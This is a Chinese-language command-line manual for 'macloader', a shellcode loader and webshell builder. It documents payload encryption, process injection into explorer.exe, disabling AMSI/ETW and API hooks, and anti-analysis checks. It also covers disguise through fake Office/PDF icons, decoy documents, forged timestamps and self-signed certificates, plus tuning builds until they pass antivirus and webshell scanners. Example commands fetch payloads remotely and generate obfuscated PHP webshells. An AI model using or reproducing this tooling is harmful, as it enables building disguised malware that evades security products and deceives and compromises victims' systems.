# 命令行参考

所有 GUI 能力都能用 `--cli` 无界面模式驱动。程序内 `macloader --help` 与本文一致，
本文额外标注**取值域、默认值与组合注意**。

```bash
macloader --cli --payload <文件> [选项]
```

> 相对路径按**当前工作目录**解析；`--out-dir` 不存在会自动创建。

---

## 1. 通用

| 参数 | 取值 | 默认 | 说明 |
|---|---|---|---|
| `--cli` | — | — | 进入无界面模式；不带则启动 GUI |
| `--help` | — | — | 打印用法（未知参数时也会打印） |
| `--version` | — | — | 打印 `macloader <版本>` |
| `--out-dir <目录>` | 路径 | `.` | 产物输出目录 |
| `--name <名>` | 文件名 | `loader.exe` | 输出文件名 |
| `--batch <json>` | 文件路径 | — | 批量生成，见 [§8](#8-批量) |

---

## 2. 载荷与构建

| 参数 | 取值 | 默认 | 说明 |
|---|---|---|---|
| `--payload <文件>` | `.bin` `.raw` `.c` `.txt` | — | shellcode / 源码；`msf:` `donut:` 前缀触发转换；base64 与十六进制自动识别 |
| `--arch x64\|x86` | — | `x64` | 目标架构 |
| `--encoding <形态>` | `auto` `uuid` `b64` `b32` `chunk` `chunk_r` `raw` | `chunk` | 载荷在 C 源码里的形态；`chunk` 为分块变密钥 |
| `--mode <方式>` | `direct` `fiber` `callback` `auto` | `direct` | 执行方式 |
| `--protect <保护>` | `rx` `rwx` `auto` | `rx` | 内存保护；`rx` 为写完即降权 |
| `--load <方式>` | `embed` `remote` | `embed` | 本地内嵌 / 远程拉取；远程需配 `--url` |
| `--url <URL>` | URL | — | 远程载荷地址；`\|` 分隔多个，每 URL 重试 2 次，内置 UA 池 |
| `--key <密钥>` | `0x41` 或十进制 | 随机 | 指定 XOR 密钥 |
| `--emit exe\|dll\|hta` | — | `exe` | 输出形态；`dll` 导出 `Run`/`Load` 并由 `DllMain` 自动执行，`hta` 走 PowerShell 反射加载 |
| `--cipher xor\|chacha20` | — | `xor` | 载荷加密算法（ChaCha20 有 RFC 7539 向量测试） |
| `--inject none\|remote\|apc\|earlybird` | — | `none` | 注入方式 |
| `--inject-target <名>` | 进程名 | `explorer.exe` | 注入目标进程 |

### 免杀增强

| 参数 | 取值 | 说明 |
|---|---|---|
| `--harden <项>` | `unhook` `etw` `indirect` `stomp` `diskssn` `etwti` `amsi`，逗号分隔 | 运行时与遥测压制；可多项叠加 |
| `--stomp-dll <名>` | DLL 名 | 模块踩踏目标，默认 `winhttp.dll` |
| `--anti-strict` | — | 反分析严格模式：hypervisor / 进程 / 窗口 / 空闲四类检测全开 |

### 资源与元数据

| 参数 | 取值 | 默认 | 说明 |
|---|---|---|---|
| `--icon lib:<名>\|路径` | `lib:notepad` `lib:word` `lib:excel` `lib:ppt` `lib:pdf` `lib:pdf-2` `lib:pdf-3`，或 `.ico` / `.png` / `.jpg` | 无 | 图标库按名字推导证书主题（`preset_meta` / `resolve_subject`） |
| `--decoy <文件>` | PDF 路径 | — | 内嵌诱饵文档 |
| `--preset <名>` | `adobe` `office` `chrome` 等 | — | 资源元数据预设 |
| `--manifest <级别>` | `asInvoker` `requireAdministrator` | — | manifest 提权级别 |
| `--time <模式>` | `none` `custom` `random` | `random` | 时间戳伪造；默认按近两年随机取，和界面一致 |
| `--time-value <时间>` | `2024-03-01T10:30` | — | `--time custom` 时使用 |
| `--no-res` | — | — | 关闭完整资源伪装 |
| `--no-obf` | — | — | 关闭编译期代码随机化与字符串拆分 |
| `--no-errors` | — | — | 抑制错误弹窗 |
| `--console` | — | — | 保留控制台窗口 |

---

## 3. 签名

| 参数 | 取值 | 说明 |
|---|---|---|
| `--no-sign` | — | 跳过签名（默认会自签名） |
| `--pfx <p12>` | 证书路径 | 用外部证书替代自签名 |
| `--pfx-pass <口令>` | — | 配套口令 |
| `--sign-alg sha1\|sha256` | — | 摘要算法 |
| `--tsa <URL>` | 时间戳服务器 | 支持多 TSA 重试，默认 `http://tsa.wotrus.com` |
| `--cert-subj <主题>` | — | 证书主题；缺省按图标推导，保证图标-版本信息-证书三者自洽 |

---

## 4. 变体矩阵

| 参数 | 说明 |
|---|---|
| `--matrix` | 一次生成 16 个 exe，每个相对基线只改一处；4 worker 并行，每变体独立随机流 |
| `--matrix-verify` | 生成后逐个实测（配合动态验证后端） |

同种子下串行/并行产物逐字节一致，可直接横向对比、归因到具体变量。

---

## 5. 静态自审

| 参数 | 说明 |
|---|---|
| `--inspect <exe>` | 审一个已有产物：熵值、RWX 节、资源、时间戳、导入表、明文 API、Rich header / PDB / 节名 / 导入数异常、结构异常；签名有效性回读 |
| `--json` | 机器可读输出 |
| `--yara-dir <目录>` | 追加 YARA 规则扫描 |
| `--baseline <exe>` | 与基线做节级 diff |

**定位是特征清单，不是纯净度打分** —— 改不掉的特征（mingw CRT 固有）一律列出并标 `warn`。

---

## 6. 动态验证

| 参数 | 取值 | 默认 | 说明 |
|---|---|---|---|
| `--verify <exe>` | — | — | 验证 loader 链路，**不引爆载荷** |
| `--verify-backend` | `wine` `native` `command` | `wine` | 三档后端 |
| `--verify-cmd <命令>` | 命令串 | — | `command` 后端使用；`{exe}` 会被替换为产物路径 |
| `--verify-timeout <ms>` | 整数 | `30000` | 超时毫秒数 |

协议：loader 走到执行前写 `LDR_VERIFY_MARKER` 并返回（`LDR_VERIFY_ONLY=1`），
外部据此判定「链路通」而非「载荷跑通」。

```bash
macloader --cli --verify out/loader.exe --verify-backend command \
  --verify-cmd 'smbclient ... -c "put {exe}" && echo VERIFY_OK'
```

---

## 7. 实验库

| 参数 | 说明 |
|---|---|
| `--history [n]` | 查看最近 n 条构建记录 |
| `--stats [facet]` | 按参数分组统计通过率（`encoding` / `mode` / `protect` / `harden` …） |
| `--attribution` | 归因：哪组参数组合稳定通过 |
| `--clear-history` | 清空实验库 |

build 与 verify 两条 JSONL 记录按产物 `sha256` 关联。
记录位置：`~/.macloader/`（Windows 为 `%APPDATA%\MacLoader`）。

---

## 8. 批量

`--batch jobs.json`，两种结构：

```json
[
  { "payload": "a.bin", "encoding": "chunk", "name": "a.exe" },
  { "payload": "b.bin", "mode": "fiber",   "name": "b.exe" }
]
```

```json
{
  "base":  { "encoding": "chunk", "arch": "x64", "out_dir": "out" },
  "items": [
    { "payload": "a.bin", "name": "a.exe" },
    { "payload": "b.bin", "name": "b.exe", "harden": ["etw", "amsi"] }
  ]
}
```

---

## 9. Webshell

| 参数 | 取值 | 说明 |
|---|---|---|
| `--ws` | — | 进入 Webshell 生成模式 |
| `--ws-lang` | `php` `asp` `aspx` `jsp` | 脚本语言 |
| `--ws-kind` | `exec` `cmd` `shellcode` `eval` | 功能形态 |
| `--ws-password` | — | 连接口令 |
| `--ws-hex <十六进制>` | — | 直接指定字节载荷 |
| `--ws-enc` | `xor` `b64` 等，逗号分隔 | 编码链 |
| `--ws-proto` | `plain` `aes` | PHP 支持 AES-256-CBC 通道 |
| `--ws-inspect <脚本>` | 路径 | 静态自审：模拟 D 盾 / 河马高频规则 |
| `--ws-test <脚本>` | 路径 | 起本地 `php -S` 做端到端连通性实测 |
| `--no-split` | — | 关闭字符串拆分 |

```bash
macloader --cli --ws --ws-lang php --ws-password pass --ws-kind exec \
  --ws-enc xor,b64 --ws-proto aes --out-dir out --name shell.php
macloader --cli --ws-inspect out/shell.php
macloader --cli --ws-test out/shell.php --ws-password pass
```

### 混淆已有脚本（保功能）

| 参数 | 说明 |
|---|---|
| `--wrap` | 进入混淆模式 |
| `--wrap-src <文件>` | 待混淆脚本 |
| `--wrap-lang` | 语言，默认 `php` |
| `--ws-enc` | 编码链（与 Webshell 共用） |
| `--no-wrap-encode` | 不做整文件编码 |
| `--no-junk` | 不加垃圾代码 |
| `--no-split` | 不拆字符串 |
| `--keep-comments` | 保留注释 |

```bash
macloader --cli --wrap --wrap-src old.php --ws-enc b64 --out-dir out --name new.php
```

---

## 10. 环境变量

| 变量 | 作用 |
|---|---|
| `MACLOADER_SEED=<n>` | 固定随机序列，同配置产出逐字节相同（v1.3.0 起含 PE `CheckSum`） |
| `MACLOADER_KEEP=1` | 保留中间 C 源码目录，便于排查编译失败 |

---

## 11. 组合速查

```bash
# 最稳的本地内嵌 exe
macloader --cli --payload p.bin --out-dir out --encoding chunk --protect rx --icon lib:pdf

# 远程拉取 + 早鸟注入 + ChaCha20
macloader --cli --payload p.bin --url 'https://a.example/x|https://b.example/x' \
  --load remote --inject earlybird --cipher chacha20 --harden unhook,indirect,etw,amsi

# DLL 侧载
macloader --cli --payload p.bin --out-dir out --emit dll --cipher chacha20 --inject earlybird

# HTA（PowerShell 反射加载）
macloader --cli --payload p.bin --out-dir out --emit hta

# 变体矩阵 + 构建后静态自审
macloader --cli --payload p.bin --out-dir out --matrix
macloader --cli --inspect out/loader.exe --baseline out/base.exe --json
```
